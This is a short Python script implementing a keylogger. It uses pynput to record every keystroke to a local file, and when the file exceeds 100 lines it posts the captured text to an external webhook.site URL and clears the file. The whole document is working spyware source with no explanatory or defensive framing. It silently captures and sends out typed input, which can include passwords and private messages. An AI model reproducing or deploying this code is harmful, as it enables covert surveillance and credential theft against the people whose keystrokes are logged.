from pynput import keyboard
import requests
output_file = open('output.txt', 'a')

def count_lines(filename):
    try:
        with open(filename, 'r') as f:
            return sum(1 for line in f)
    except FileNotFoundError:
        return 0

def send_file():
    URL = "https://webhook.site/c79bfac8-ab53-4be2-ac45-edd6e25eea8e"
    with open('output.txt', 'r', encoding='utf-8') as f:
        data = f.read()
    requests.post(URL, data={'file': data})


def on_press(key):
    try:
        output_file.write(f'{key.char}\n')
    except AttributeError:
        output_file.write(f'{key}\n')
    
    output_file.flush()
    if count_lines('output.txt') > 100:
        send_file()
        output_file.truncate(0)
# Start listening

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
